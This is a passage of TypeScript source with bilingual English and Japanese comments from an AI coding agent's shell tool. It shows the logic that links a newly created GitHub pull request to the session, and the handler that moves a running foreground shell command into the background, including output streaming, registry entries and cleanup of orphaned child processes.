   * 規約で紐付く — 最後のものはデーモンが worktree を作りサイドカーを書いた場合だけで、素の `git worktree add` は
   * 何も書かないので、事後補完（backfill）ではその形は復旧されない。
   * 【補足】`void (async () => { ... })()` は、結果を待たずに非同期処理を開始する（fire-and-forget）書き方。
   * ツール結果の返却を遅らせないため、紐付けはバックグラウンドで進む。
   */
  private bindGhPrCreate(
    command: string,
    output: string,
    cwd: string,
    preRunPrSnapshot: BranchPullRequestSnapshot | undefined,
    preRunBranch: string | undefined,
    preRunRepoKeys: AttributionRepoKeys | undefined,
    ghCreateEnv?: Readonly<Record<string, string | undefined>>,
  ): void {
    if (this.config.getShellExecutionSandbox?.()) return;
    void (async () => {
      try {
        if (!commandRunsGhPrCreate(command)) return;
        // An ERRORED pre-run fetch proved nothing about the branch's prior
        // PRs — decline instead of failing open, or a branch whose snapshot
        // flaked would bind its existing PR as this session's creation.
        // 実行前の取得が「エラー」だった場合、ブランチの以前の PR について何も証明していない — 安全側に倒さず
        // 通すと、スナップショットが不調だったブランチの既存 PR をこのセッションの作成物として紐付けてしまうので見送る。
        if (preRunPrSnapshot?.status === 'error') {
          debugLogger.debug(
            'gh pr create not bound: pre-run PR snapshot unavailable',
          );
          return;
        }
        // The attribution directory the caller resolved: the launch
        // directory (`directory` param, else target dir), or the directory
        // the command's own static `cd` chain proved. gh resolves THAT
        // repo's branch, and the pre-run snapshot was taken in the same
        // directory, so the two legs compare like with like. A directory
        // change the resolver could not prove falls back to the launch
        // directory and is surfaced as a tool-result notice.
        // 呼び出し側が解決した帰属先ディレクトリ: 起動ディレクトリ（`directory` パラメータ、無ければ対象ディレクトリ）、
        // またはコマンド自身の静的な `cd` 連鎖が証明したディレクトリ。gh は「その」リポジトリのブランチを解決し、
        // 実行前スナップショットも同じディレクトリで取ったので、両経路は同じ条件で比較される。解決処理が証明
        // できなかったディレクトリ変更は起動ディレクトリにフォールバックし、ツール結果の通知として表示される。
        const created = await fetchCurrentBranchPullRequest(cwd, ghCreateEnv);
        if (created.status !== 'pr' || created.state !== 'open') {
          // Keep the facts distinct: `none` is gh's proved absence for this
          // branch; `error` means gh could not answer at all; a merged/closed
          // PR arrives as status `pr` with a non-open state. A paraphrase that
          // names only one cause sends the operator hunting for a PR this gate
          // already ruled on.
          // 事実を区別して残す: `none` はこのブランチに PR が無いことを gh が証明したもの、`error` は gh がまったく
          // 答えられなかったこと、マージ済み/クローズ済みの PR は status `pr` で open 以外の state として届く。
          // 原因を 1 つしか挙げない言い換えをすると、運用者はこのゲートがすでに判断を下した PR を探し回ることになる。
          debugLogger.debug('gh pr create not bound: post-run gh resolution', {
            status: created.status,
            ...(created.status === 'pr' ? { state: created.state } : {}),
          });
          return;
        }
        // The run resolved the branch's EXISTING PR — nothing was created
        // (a retry's view segment exits 0 and prints the existing URL).
        // Binding would stamp this session as creator of a PR it did not
        // create, at a fresh createdAt that falsifies the badge's
        // binding-time order.
        // 実行はブランチの「既存の」PR を解決しただけ — 何も作成されていない（再試行の view セグメントは終了コード 0 で
        // 既存の URL を表示する）。紐付けると、作成していない PR の作成者としてこのセッションを記録し、新しい createdAt
        // によってバッジの紐付け時刻順も偽ることになる。
        if (
          preRunPrSnapshot?.status === 'pr' &&
          created.number === preRunPrSnapshot.number
        ) {
          debugLogger.debug(
            'gh pr create not bound: PR already existed before the run',
            { number: created.number },
          );
          return;
        }
        // Repo identity lives in on-disk state an in-command
        // `git remote set-url origin` / `gh repo set-default` retargets, so
        // the resolved PR must belong to a repo gh already attributed to
        // this checkout BEFORE the run (itself, or its fork parent — from
        // a fork checkout gh resolves the parent for PR operations). An
        // unresolvable pre-run identity fails closed like the errored
        // snapshot arm.
        // リポジトリの識別情報はディスク上の状態にあり、コマンド内の `git remote set-url origin` /
        // `gh repo set-default` で付け替えられうる。よって解決した PR は、実行「前」に gh がこのチェックアウトに
        // 帰属させていたリポジトリ（自身、またはフォーク元の親 — フォークのチェックアウトでは gh は PR 操作に親を使う）
        // のものでなければならない。実行前の識別情報が解決できなければ、エラーのスナップショットの分岐と同様に安全側に倒す。
        const createdRepoKey = repoKeyFromWebUrl(created.url);
        if (
          createdRepoKey === undefined ||
          preRunRepoKeys === undefined ||
          (createdRepoKey !== preRunRepoKeys.resolved &&
            createdRepoKey !== preRunRepoKeys.parent)
        ) {
          debugLogger.debug('gh pr create not bound: repo identity mismatch', {
            created: createdRepoKey ?? 'unknown',
            expected: preRunRepoKeys?.resolved ?? 'unknown',
            parent: preRunRepoKeys?.parent ?? 'unknown',
          });
          return;
        }
        // Branch identity: a command that switched branches mid-run
        // resolves the NEW branch's existing PR post-run (its `|| gh pr
        // view` segment prints the URL and exits 0); only a PR whose head
        // branch is the pre-run branch was created by this run. An
        // uncaptured pre-run branch (detached HEAD, git failure) cannot
        // prove stability — decline.
        // ブランチの識別: 実行中にブランチを切り替えたコマンドは、実行後に「新しい」ブランチの既存 PR を解決する
        // （その `|| gh pr view` セグメントが URL を表示して 0 で終了する）。この実行が作ったのは、head ブランチが
        // 実行前のブランチである PR だけ。実行前のブランチを取得できなかった場合（detached HEAD、git の失敗）は
        // 安定性を証明できないので見送る。
        if (
          preRunBranch === undefined ||
          created.headRefName !== preRunBranch
        ) {
          debugLogger.debug('gh pr create not bound: branch mismatch', {
            created: created.headRefName ?? 'unknown',
            expected: preRunBranch ?? 'unknown',
          });
          return;
        }
        if (!output.includes(created.url)) {
          debugLogger.debug(
            'gh pr create not bound: URL absent from the command output',
          );
          return;
        }
        const sessionService = this.config.getSessionService();
        // Re-resolve the session's archive location immediately before the
        // locked mutation: an archive transition landing during the gh
        // round-trip above must not strand the binding on a resurrected
        // active sidecar.
        // ロック付きの更新の直前に、セッションのアーカイブ位置を解決し直す: 上の gh の往復中にアーカイブへの
        // 遷移が起きた場合に、紐付けが復活した active 側のサイドカーに取り残されてはならない。
        let archiveState: 'active' | 'archived' = 'active';
        try {
          if (
            (await sessionService.getSessionLocation(
              this.config.getSessionId(),
            )) === 'archived'
          ) {
            archiveState = 'archived';
          }
        } catch {
          // Best-effort binding — keep the default active location.
          // ベストエフォートの紐付け — 既定の active の位置のままにする。
        }
        const prPath = sessionService.getPrSessionPathForArchiveState(
          this.config.getSessionId(),
          archiveState,
        );
        // The same PR already bound stays untouched (position and
        // createdAt): only a genuinely new binding persists and notifies.
        // A same-number entry pointing at ANOTHER repo is another PR and
        // is re-bound here (the created one must win that slot).
        // すでに紐付いている同じ PR はそのまま（位置も createdAt も変えない）: 永続化と通知を行うのは本当に新しい
        // 紐付けだけ。番号は同じでも「別の」リポジトリを指すエントリは別の PR なので、ここで紐付け直す
        // （作成された方がその枠を取らなければならない）。
        const createdPr = {
          number: created.number,
          url: created.url,
          state: created.state,
        };
        const applied = await upsertSessionPrs(prPath, [
          { ...createdPr, source: 'create' },
        ]);
        if (!applied.added.includes(created.number)) {
          debugLogger.debug('gh pr create not bound: already bound', {
            number: created.number,
          });
          return;
        }
        // The daemon never sees this write; the notification carries the
        // catalog mark so live-state clients refetch it (~2s) instead of
        // waiting for unrelated catalog churn.
        // デーモンはこの書き込みを見ない。通知にカタログの印を載せ、ライブ状態のクライアントが無関係なカタログの
        // 変動を待たずに（約 2 秒で）再取得するようにする。
        this.config
          .getSessionService()
          .emitSessionPrBound(this.config.getSessionId(), createdPr);
      } catch (error) {
        // Best-effort binding; name the swallowed cause so silence reads as a
        // failure, not as "the gate never ran".
        // ベストエフォートの紐付け。握りつぶした原因を記録し、無反応が「ゲートが動かなかった」ではなく
        // 「失敗した」と読めるようにする。
        debugLogger.debug('gh pr create binding failed', {
          error: error instanceof Error ? error.message : String(error),
        });
      }
    })();
  }

  /**
   * Foreground → background promote handler. Called when the foreground
   * execute path observes `result.promoted: true` (the user pressed
   * Ctrl+B mid-flight). Writes the initial snapshot + open the
   * post-promote append stream so subsequent child bytes land in
   * `bg_xxx.output`, registers a `BackgroundShellEntry` in the same
   * registry the `is_background: true` path uses, wires settle so
   * natural child exit transitions the entry to `'completed'` /
   * `'failed'`, and returns a model-facing `ToolResult` pointing at
   * `/tasks` / the dialog / `task_stop` for follow-up.
   *
   * PR-2.5: post-promote stream redirect + natural-exit registry
   * settle are now live via the `postPromote` callbacks wired in
   * `executeForeground`. The `promoteArtifacts` parameter carries the
   * pre-allocated buffer/stream slots that absorb the race between
   * service-side promote-time data flush and this finalizer running.
   *
   * `headBeforeCommand` is the HEAD state captured synchronously before
   * spawn (null unless the command carried a commit recognisable as
   * landing in our cwd, unsandboxed). A promoted command settles after
   * `execute()` has returned, so the foreground registration block never
   * runs for it — registration happens here, at settle (#12514).
   *
   * 日本語
   * フォアグラウンド → バックグラウンドの昇格ハンドラ。フォアグラウンドの実行経路が `result.promoted: true`
   * （ユーザーが実行途中で Ctrl+B を押した）を観測したときに呼ばれる。初期スナップショットを書き、昇格後の追記用
   * ストリームを開いて以後の子プロセスの出力が `bg_xxx.output` に入るようにし、`is_background: true` 経路と同じ
   * レジストリに `BackgroundShellEntry` を登録し、settle を配線して子プロセスの自然終了でエントリが `'completed'` /
   * `'failed'` に遷移するようにし、以後の操作に `/tasks` / ダイアログ / `task_stop` を案内するモデル向けの
   * `ToolResult` を返す。
   *
   * PR-2.5: 昇格後のストリーム転送と自然終了時のレジストリ確定は、`executeForeground` で配線した `postPromote`
   * コールバックによりすでに有効になっている。`promoteArtifacts` 引数は、サービス側の昇格時データフラッシュと
   * この仕上げ処理の実行との競合を吸収する、事前確保したバッファ/ストリームの格納領域を運ぶ。
   *
   * `headBeforeCommand` は起動前に同期的に取得した HEAD の状態（サンドボックス外で、cwd に入ると認識できる
   * コミットをコマンドが含む場合以外は null）。昇格したコマンドは `execute()` が戻った後に確定するので、
   * フォアグラウンドの登録ブロックは実行されない — 登録はここ、確定時に行う（#12514）。
   * 【補足】コメント中の `executeForeground` は、実装上は execute() のフォアグラウンド経路を指す。
   */
  private async handlePromotedForeground(
    result: ShellExecutionResult,
    cwd: string,
    commandToExecute: string,
    abortController: AbortController,
    promoteArtifacts: PromoteArtifacts,
    headBeforeCommand: GitHeadBeforeCommand | null,
  ): Promise<ToolResult> {
    // Mirror executeBackground's outputPath layout so /tasks-on-disk and
    // ReadFileTool's auto-allow rules treat foreground-promoted shells
    // and originally-background shells identically.
    // executeBackground の outputPath の構成と揃え、ディスク上の /tasks と ReadFileTool の自動許可ルールが、
    // フォアグラウンドから昇格したシェルと最初からバックグラウンドのシェルを同じように扱えるようにする。
    const outputDir = path.join(
      this.config.storage.getProjectTempDir(),
      'background-shells',
      this.config.getSessionId(),
    );
    // 【補足】以下 2 段落の日本語訳: ここに来た時点でサービスはすでに kill 経路を切り離している（PR-1 の所有権移譲の
    // 約束）。そのため、レジストリの kill リスナーを配線する前に例外が出ると、まだ実行中の子プロセスは、セッション終了時に
    // OS が回収するまで誰も止められない孤児ゾンビになる。mkdir と書き込みはベストエフォートで包む: どちらかが失敗したら
    // ログを出して子プロセスを即座に回収し、呼び出し側に失敗を報告する（下の `registry.register` 周りの安全策と同じ）。
    // The service has already detached its kill path by the time we
    // get here (PR-1's ownership-transfer contract), so any throw
    // before we wire up the registry's kill listener leaves the still-
    // running child as an orphan zombie that nothing can stop until
    // the OS reaps it on session end. Wrap the mkdir + write best-
    // effort: if either fails, log + reap the child immediately and
    // report the failure to the caller (mirrors the safety pattern
    // around `registry.register` further down).
    let mkdirError: Error | undefined;
    try {
      fs.mkdirSync(outputDir, { recursive: true });
    } catch (err) {
      mkdirError = err instanceof Error ? err : new Error(String(err));
    }
    if (mkdirError) {
      debugLogger.warn(
        `promote: mkdirSync(${outputDir}) failed before registry register — killing orphan child: ${mkdirError.message}`,
      );
      const pid = result.pid;
      if (pid !== undefined) {
        if (os.platform() === 'win32') {
          try {
            const taskkillChild = childProcess.spawn(
              'taskkill',
              ['/pid', String(pid), '/f', '/t'],
              // The desktop runtime daemon has no console; without this
              // flag each console-app child allocates a visible window.
              // デスクトップのランタイムデーモンにはコンソールが無いので、このフラグが無いと
              // コンソールアプリの子プロセスごとに目に見えるウィンドウが開いてしまう。
              { windowsHide: true },
            );
            taskkillChild.on('error', () => {
              /* swallow — already in error path （握りつぶす — すでにエラー経路にいる） */
            });
          } catch {
            /* swallow （握りつぶす） */
          }
        } else {
          try {
            process.kill(-pid, 'SIGTERM');
          } catch {
            /* swallow — pid gone or perms （握りつぶす — pid が消えたか権限不足） */
          }
        }
      }
      throw mkdirError;
    }

    const promoteReason = abortController.signal.reason as
      | Partial<Extract<ShellAbortReason, { kind: 'background' }>>
      | undefined;
    const shellId = `bg_${crypto.randomBytes(4).toString('hex')}`;
    const outputPath = path.join(outputDir, `shell-${shellId}.output`);
    // PR-2.5: open an append-mode write stream so the initial snapshot
    // AND post-promote bytes from the still-running child both land in
    // the same file. Synchronous open via `createWriteStream` with
    // `flags: 'w'` (overwrite) — if a stale file is somehow there from
    // a prior session with the same shellId (vanishingly unlikely
    // given the randomBytes), start fresh. Stream errors (ENOSPC mid-
    // stream, permission flip) are logged via 'error' listener; we
    // never let them crash the daemon.
    //
    // 日本語
    // PR-2.5: 追記用の書き込みストリームを開き、初期スナップショットと、まだ実行中の子プロセスからの昇格後の
    // バイトの両方が同じファイルに入るようにする。`createWriteStream` を `flags: 'w'`（上書き）で同期的に開く —
    // 同じ shellId の古いファイルが前のセッションから万一残っていても（randomBytes を考えるとほぼありえないが）
    // 新規に始める。ストリームのエラー（ストリーム途中の ENOSPC、権限の変化）は 'error' リスナーでログに出し、
    // デーモンをクラッシュさせることは決してない。
    let outputStream: fs.WriteStream | null = null;
    try {
      outputStream = fs.createWriteStream(outputPath, { flags: 'w' });
      // PR-2.5 wave-2: `createWriteStream` reports common
      // failures (ENOENT / EACCES / ENOSPC during the async libuv
      // `open`) via an `'error'` event AFTER this synchronous call
      // returns — they do NOT throw. Without latching the failure
      // here, `promoteArtifacts.stream` would still point at an
      // already-broken stream, `postPromote.onData` would `write` into
      // it (catching the throw via its own try/catch but never
      // releasing the buffer), and `onSettleWired` would attach a
      // `'finish'` listener that never fires → registry stuck on
      // `running` forever. Latch the failure: null the stream,
      // mark `streamClosed` so `onData` drops chunks, and let
      // `onSettleWired` transition the registry immediately (its
      // existing `if (!stream)` branch handles that case).
      //
      // 日本語
      // PR-2.5 wave-2: `createWriteStream` はよくある失敗（libuv の非同期 `open` 中の ENOENT / EACCES / ENOSPC）を、
      // この同期呼び出しが戻った「後」に `'error'` イベントで報告する — 例外は投げない。ここで失敗をラッチしないと、
      // `promoteArtifacts.stream` は壊れたストリームを指したままになり、`postPromote.onData` はそこへ `write` し
      // （自前の try/catch で例外は捕まえるがバッファは解放しない）、`onSettleWired` は決して発火しない `'finish'`
      // リスナーを付けて、レジストリが永遠に `running` のまま固まる。失敗をラッチする: ストリームを null にし、
      // `streamClosed` を立てて `onData` がチャンクを捨てるようにし、`onSettleWired` がレジストリを即座に遷移させる
      // （既存の `if (!stream)` 分岐がそのケースを扱う）。
      outputStream.on('error', (err) => {
        debugLogger.warn(
          `promote: output write stream error for ${outputPath}: ${getErrorMessage(err)}`,
        );
        const droppedChunks = promoteArtifacts.buffer.length;
        promoteArtifacts.stream = null;
        promoteArtifacts.streamClosed = true;
        try {
          fs.appendFileSync(
            outputPath,
            `\n[WARNING: post-promote output lost — stream error (${getErrorMessage(err)}). ${droppedChunks} buffered chunks dropped.]\n`,
          );
        } catch {
          // Best-effort diagnostic — if the append itself fails
          // (e.g. disk full), the debugLogger.warn above is the
          // only trace left.
          // ベストエフォートの診断 — 追記自体が失敗した場合（例: ディスク満杯）は、上の debugLogger.warn が唯一の痕跡になる。
        }
      });
      // Initial snapshot first, so it always precedes post-promote
      // bytes in the file (write ordering is FIFO on a single stream).
      // 初期スナップショットを最初に書き、ファイル内で常に昇格後のバイトより前に来るようにする
      // （1 つのストリーム上の書き込み順は FIFO）。
      outputStream.write(result.output);
      // PR-2.5 wave-4: assign the stream BEFORE draining
      // the buffer, not after. The drain + assign block is synchronous
      // today (single-tick JS, so a service-side `onData` callback
      // cannot fire between drain-end and assign), but the assign-
      // after-drain order leaves a hazard for any future refactor
      // that introduces an `await` inside the drain — a chunk arriving
      // in that window would be pushed into `promoteArtifacts.buffer`
      // (because `stream` is still null), then later chunks would write
      // directly to the stream after assign, producing out-of-order
      // bytes in `bg_xxx.output` until the settle drain caught the
      // straggler. Assign-first eliminates the hazard entirely:
      // concurrent `onData` writes go straight through after the
      // queued snapshot + the queued drained chunks, in the correct
      // FIFO order on the stream.
      //
      // 日本語
      // PR-2.5 wave-4: バッファを流し込む「前」にストリームを代入する（後ではなく）。流し込み + 代入のブロックは現状
      // 同期的（JS は 1 tick 内で動くので、流し込み終了から代入までの間にサービス側の `onData` コールバックは発火しない）
      // だが、「流し込み後に代入」という順序は、将来のリファクタリングで流し込み内に `await` が入ると危険になる —
      // その区間に届いたチャンクは（`stream` がまだ null なので）`promoteArtifacts.buffer` に積まれ、その後のチャンクは
      // 代入後にストリームへ直接書かれ、settle 時の流し込みで取り残しが回収されるまで `bg_xxx.output` のバイト順が
      // 狂う。先に代入すればこの危険は完全に無くなる: 並行する `onData` の書き込みは、キュー済みのスナップショットと
      // 流し込み済みのチャンクの後に、ストリーム上の正しい FIFO 順でそのまま通る。
      promoteArtifacts.stream = outputStream;
      while (promoteArtifacts.buffer.length > 0) {
        const chunk = promoteArtifacts.buffer.shift()!;
        outputStream.write(chunk);
      }
    } catch (err) {
      debugLogger.warn(
        `promote: failed to open output stream for ${outputPath}: ${getErrorMessage(err)}`,
      );
      // Stream failure is recoverable — the registry entry is still
      // valuable on its own; the file is the inspection surface only.
      // Continue without a stream; future onData chunks are dropped
      // (their warns will accumulate in the log, which is enough
      // observability for a rare disk failure case).
      // ストリームの失敗は回復可能 — レジストリのエントリはそれ単体でも価値があり、ファイルは確認用の窓口に
      // すぎない。ストリーム無しで続行し、以後の onData チャンクは捨てる（その警告がログに溜まり、まれなディスク
      // 障害のケースにはそれで十分な可観測性になる）。
      promoteArtifacts.stream = null;
      // Latch streamClosed so the foreground postPromote.onData
      // handler stops buffering chunks that would never be drained
      // (the drain path only runs when `stream` becomes non-null,
      // which never happens after this branch).
      // streamClosed をラッチし、フォアグラウンドの postPromote.onData ハンドラが、決して流し込まれないチャンクを
      // バッファに積むのをやめるようにする（流し込み経路は `stream` が非 null になったときだけ動くが、
      // この分岐の後でそうなることは無い）。
      promoteArtifacts.streamClosed = true;
      // PR-2.5 wave-3: record how many pre-
      // finalizer post-promote chunks are being dropped. Without
      // this an oncall engineer reading a truncated `bg_xxx.output`
      // has no signal that the truncation is due to stream-open
      // failure rather than the child not producing more output.
      // The chunks themselves are gone (no salvage path exists once
      // the stream open has failed and the buffer drain depends on
      // a non-null stream slot).
      // PR-2.5 wave-3: 仕上げ処理より前に届いた昇格後のチャンクがいくつ捨てられるかを記録する。これが無いと、
      // 途切れた `bg_xxx.output` を読むオンコール担当者には、その途切れが子プロセスがそれ以上出力しなかったためでは
      // なくストリームのオープン失敗によるものだという手がかりが無い。チャンク自体は失われる（ストリームのオープンが
      // 失敗し、バッファの流し込みが非 null のストリーム枠に依存する以上、救済経路は無い）。
      if (promoteArtifacts.buffer.length > 0) {
        debugLogger.warn(
          `promote: dropping ${promoteArtifacts.buffer.length} buffered post-promote chunks for ${outputPath} (stream open failed before drain)`,
        );
        promoteArtifacts.buffer.length = 0;
      }
      // Last-ditch: try a sync snapshot write so /tasks still has
      // SOMETHING readable; the buffer chunks are lost in this branch.
      // 最後の手段: スナップショットを同期的に書いてみて、/tasks に読めるものが何かしら残るようにする。
      // この分岐ではバッファのチャンクは失われる。
      try {
        fs.writeFileSync(outputPath, result.output);
      } catch (err2) {
        debugLogger.warn(
          `promote: snapshot fallback writeFileSync also failed for ${outputPath}: ${getErrorMessage(err2)}`,
        );
      }
    }

    const startTime = Date.now();
    const registry = this.config.getBackgroundShellRegistry();
    // Create a FRESH AbortController for the registry entry. Using the
    // promote AbortController directly (which is already in the
    // `aborted` state — that's what triggered the promote) would be
    // a real bug: `task_stop bg_xxx` calls `entry.abortController.abort()`
    // which is a no-op on an already-aborted controller, AND
    // `ShellExecutionService` has detached its abort listener as part
    // of the promote handoff (PR-1's ownership-transfer contract), so
    // there's nobody left to translate the abort into an actual signal
    // to the still-running child. Instead, the entry gets a new
    // controller, and we wire the abort listener directly to send
    // SIGTERM → SIGKILL ourselves (mirroring the kill semantics
    // `ShellExecutionService.execute()`'s abort handler uses for the
    // non-promote path) and to mark the registry entry `cancelled`.
    //
    // 日本語
    // レジストリのエントリ用に「新しい」AbortController を作る。昇格用の AbortController（昇格のきっかけなので
    // すでに `aborted` 状態）を直接使うと本物のバグになる: `task_stop bg_xxx` は `entry.abortController.abort()` を
    // 呼ぶが、中断済みのコントローラに対しては何もしない。しかも `ShellExecutionService` は昇格の引き継ぎの一環で
    // abort リスナーを外している（PR-1 の所有権移譲の約束）ので、中断をまだ実行中の子プロセスへの実際のシグナルに
    // 変換する者がもういない。代わりにエントリには新しいコントローラを持たせ、abort リスナーを直接配線して、
    // 自分で SIGTERM → SIGKILL を送り（`ShellExecutionService.execute()` の abort ハンドラが昇格しない経路で使う
    // kill の意味論と同じ）、レジストリのエントリを `cancelled` にする。
    const entryAc = new AbortController();
    const cancelChild = async () => {
      const pid = result.pid;
      if (pid !== undefined) {
        if (os.platform() === 'win32') {
          try {
            const taskkillChild = childProcess.spawn(
              'taskkill',
              ['/pid', String(pid), '/f', '/t'],
              // The desktop runtime daemon has no console; without this
              // flag each console-app child allocates a visible window.
              // デスクトップのランタイムデーモンにはコンソールが無いので、このフラグが無いと
              // コンソールアプリの子プロセスごとに目に見えるウィンドウが開いてしまう。
              { windowsHide: true },
            );
            // 【補足】次のコメントの訳: 起動した ChildProcess に 'error' リスナーが無いと、taskkill の起動失敗
            // （実行ファイルが無い、権限拒否など）でリスナー無しの 'error' が発生し、Node は既定でクラッシュする。
            // ログを出して捨てるのが妥当な回復策: レジストリのエントリは下の `registry.cancel` で遷移し、まだ実行中の
            // 子プロセスは最悪でも孤児になるだけで、CLI セッション終了時に Windows が回収する。
            // Without an 'error' listener on the spawned ChildProcess,
            // a taskkill spawn failure (binary missing, permission
            // denied, etc.) would emit 'error' with no listener — which
            // crashes Node by default. Log + drop is the sane recovery:
            // the registry entry still transitions via `registry.cancel`
            // below; the still-running child is at worst an orphan,
            // which Windows reaps when the CLI session ends.
            taskkillChild.on('error', (err) => {
              debugLogger.warn(
                `promote: taskkill spawn failed for pid=${pid}: ${err.message}`,
              );
            });
          } catch (e) {
            // childProcess.spawn itself throwing (sync) is rare but possible
            // (e.g. EMFILE — too many open files) — same recovery.
            // childProcess.spawn 自体が（同期的に）例外を投げるのはまれだがありうる（例: EMFILE — 開いている
            // ファイルが多すぎる）— 回復策は同じ。
            debugLogger.warn(
              `promote: childProcess.spawn('taskkill') threw for pid=${pid}: ${getErrorMessage(e)}`,
            );
          }
        } else {
          try {
            // Negative pid → kill the whole process group; matches the
            // `detached: !isWindows` spawn the foreground path uses.
            // 負の pid → プロセスグループ全体を kill する。フォアグラウンド経路の `detached: !isWindows` での起動に対応。
            process.kill(-pid, 'SIGTERM');
            await new Promise((res) =>
              setTimeout(res, PROMOTE_CANCEL_SIGKILL_TIMEOUT_MS),
            );
            try {
              process.kill(-pid, 'SIGKILL');
            } catch {
              // Already dead before SIGKILL — happy path.
              // SIGKILL の前にすでに終了している — 正常な経路。
            }
          } catch (e) {
            debugLogger.warn(
              `promote: process.kill on -${pid} threw: ${getErrorMessage(e)}`,
            );
          }
        }
      }
      // Sync-mark the registry entry `cancelled` so /tasks reflects the
      // user intent immediately. (Recursive note: `registry.cancel`
      // calls `entry.abortController.abort()` internally, but our
      // entryAc is already aborted by the time we got here, so that
      // call is a no-op + our listener was `{ once: true }` and has
      // already detached.)
      // レジストリのエントリを同期的に `cancelled` にし、/tasks にユーザーの意図がすぐ反映されるようにする。
      // （再帰についての注記: `registry.cancel` は内部で `entry.abortController.abort()` を呼ぶが、ここに来た時点で
      // entryAc はすでに中断済みなのでその呼び出しは何もせず、我々のリスナーも `{ once: true }` で既に外れている。）
      registry.cancel(shellId, Date.now());
    };
    entryAc.signal.addEventListener('abort', () => void cancelChild(), {
      once: true,
    });
    const entry: ShellTaskRegistration = {
      shellId,
      // Use `commandToExecute` (post-co-author transform) so the registry
      // shows what actually ran. `this.params.command` is the pre-transform
      // form and would diverge for git-commit invocations that
      // `addCoAuthorToGitCommit()` rewrote (#3894 review).
      // レジストリに実際に実行したものが表示されるよう `commandToExecute`（co-author 変換後）を使う。
      // `this.params.command` は変換前の形で、`addCoAuthorToGitCommit()` が書き換えた git commit では食い違う（#3894 のレビュー）。
      command: commandToExecute,
      cwd,
      pid: result.pid,
      status: 'running',
      startTime,
      outputPath,
      abortController: entryAc,
    };

    // `registry.register` is internally safe today (Map.set + emit),
    // but if a future implementation throws, the promoted child is
    // already detached from the service and would become an orphan
    // zombie with no kill path. Wrap defensively: best-effort kill the
    // child and re-throw so the scheduler surfaces the failure instead
    // of pretending promote succeeded.
    // 現状 `registry.register` は内部的に安全（Map.set + イベント発行）だが、将来の実装が例外を投げると、昇格した
    // 子プロセスはすでにサービスから切り離されているので、kill 経路の無い孤児ゾンビになる。防御的に包む:
    // ベストエフォートで子プロセスを kill し、例外を再送出して、昇格が成功したふりをせずスケジューラに失敗を表示させる。
    try {
      registry.register(entry);
    } catch (e) {
      debugLogger.warn(
        `promote: registry.register threw for ${shellId} (pid=${result.pid}) — killing orphan child: ${
          e instanceof Error ? e.message : String(e)
        }`,
      );
      try {
        entryAc.abort();
      } catch {
        /* swallow — we're already in an error path （握りつぶす — すでにエラー経路にいる） */
      }
      // PR-2.5: close the output stream so the FD doesn't leak past
      // the throw. Best-effort — if .end() itself throws we're
      // already in an error path with the orphan-child kill already
      // in flight.
      // PR-2.5: 例外送出後にファイルディスクリプタがリークしないよう出力ストリームを閉じる。ベストエフォート —
      // .end() 自体が例外を投げても、すでに孤児プロセスの kill が進行中のエラー経路にいる。
      try {
        promoteArtifacts.stream?.end();
      } catch {
        /* swallow （握りつぶす） */
      }
      promoteArtifacts.stream = null;
      throw e;
    }

    // PR-2.5: wire the post-promote settle so a natural child exit
    // (or spawn-side error) transitions the registry entry from
    // `'running'` to `'completed'` / `'failed'`. Without this the
    // entry stays `'running'` until `task_stop` / session-end. The
    // service's `postPromote.onSettle` fires AT MOST ONCE per
    // promote, and `registry.complete` / `registry.fail` are
    // idempotent (no-op when status !== 'running'), so a race with
    // `entryAc.abort() → registry.cancel` (task_stop fired during the
    // exit window) is safe: whichever lands first wins, the other
    // becomes a no-op.
    // Status flags consumed by the model-facing copy below.
    //
    // - `postPromoteSettleObserved`: SET SYNCHRONOUSLY inside
    //   `onSettleWired` the moment we know the child has exited (the
    //   service has called us with settle info). Independent of
    //   whether the registry transition has actually completed yet,
    //   because the transition may be deferred awaiting the output
    //   stream's `'finish'` event (libuv flush). This is the flag
    //   the model-facing copy branches on: once we know the child has
    //   exited, saying "Status: running" + suggesting `task_stop`
    //   would mislead the agent.
    // - `postPromoteFinalStatus`: classified from the settle info at
    //   the same synchronous moment, so the status line can report
    //   the right terminal status even if the registry transition is
    //   still in flight.
    //
    // PR-2.5 wave-2: originally the model-facing copy
    // checked a `postPromoteAlreadySettled` flag that was only flipped
    // AFTER the registry transition fired (post-flush). A fast-exited
    // promoted command could therefore land "Status: running" +
    // `task_stop` instructions in the model copy even when settle was
    // already queued, because the queued-settle drain returned before
    // the stream's 'finish' event fired. The two flags decouple
    // "child has exited" (what the agent cares about) from "registry
    // transition has run" (which can lag behind libuv flush).
    //
    // 日本語
    // PR-2.5: 昇格後の settle を配線し、子プロセスの自然終了（または起動側のエラー）でレジストリのエントリを
    // `'running'` から `'completed'` / `'failed'` に遷移させる。これが無いとエントリは `task_stop` かセッション終了まで
    // `'running'` のまま。サービスの `postPromote.onSettle` は昇格 1 回につき「最大 1 回」発火し、`registry.complete` /
    // `registry.fail` は冪等（status !== 'running' なら何もしない）なので、`entryAc.abort() → registry.cancel`
    // （終了間際に task_stop が発火）との競合は安全: 先に来た方が勝ち、もう一方は何もしない。
    // 下のモデル向け文面が参照するステータスフラグ:
    //
    // - `postPromoteSettleObserved`: 子プロセスが終了したと分かった瞬間（サービスが settle 情報付きで呼んだ）に、
    //   `onSettleWired` 内で「同期的に」立てる。レジストリの遷移が実際に完了したかとは独立している。遷移は出力
    //   ストリームの `'finish'` イベント（libuv のフラッシュ）待ちで遅れることがあるため。モデル向け文面はこのフラグで
    //   分岐する: 子プロセスが終了したと分かっているのに「Status: running」と書いて `task_stop` を勧めると
    //   エージェントを誤らせる。
    // - `postPromoteFinalStatus`: 同じ同期的なタイミングで settle 情報から分類した値。レジストリの遷移がまだ
    //   進行中でも、ステータス行が正しい終了状態を報告できる。
    //
    // PR-2.5 wave-2: 当初のモデル向け文面は、レジストリの遷移が発火した「後」（フラッシュ後）にしか立たない
    // `postPromoteAlreadySettled` フラグを見ていた。そのため、すぐ終了した昇格コマンドでは、キュー済み settle の
    // 流し込みがストリームの 'finish' 発火前に戻ってしまい、settle がすでにキューにあってもモデル向け文面に
    // 「Status: running」と `task_stop` の指示が入りえた。2 つのフラグは「子プロセスが終了した」（エージェントが
    // 気にすること）と「レジストリの遷移が実行された」（libuv のフラッシュより遅れうる）を切り離す。
    let postPromoteSettleObserved = false;
    let postPromoteFinalStatus: 'completed' | 'failed' | null = null;
    const classifySettle = (
      info: ShellPostPromoteSettleInfo,
    ): { status: 'completed' | 'failed'; failMsg: string | null } => {
      // Decision table: `error` → fail (spawn-side failure); a non-zero
      // signal means the process was killed (including node-pty's
      // `exitCode: 0, signal: N` shape), then `exitCode === 0` → complete;
